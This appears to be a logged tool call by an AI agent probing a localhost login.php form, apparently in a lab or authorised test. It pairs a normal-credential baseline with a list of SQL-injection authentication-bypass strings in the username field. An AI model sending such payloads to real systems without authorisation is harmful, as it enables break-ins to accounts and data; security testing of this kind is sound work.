# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_reason":"login.php POST 认证探测: 正常凭据基线 + SQL 注入绕过候选, 单变量对照","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"concurrent":1,"form":{"password":"{{params::row(p)}}","username":"{{params::row(u)}}"},"fuzztag":true,"max-body-size":1200,"max-requests":10,"method":"POST","redirect-times":0,"timeout":10,"url":"http://127.0.0.1:33085/login.php","variables":{"p":["test","admin","x","x","x","x","x","x"],"u":["test","admin","admin' -- -","' OR 1=1 -- -","admin'#","' OR '1'='1","admin' OR '1'='1","\" OR 1=1 -- -"]}},"identifier":"probe_login_post"}
```

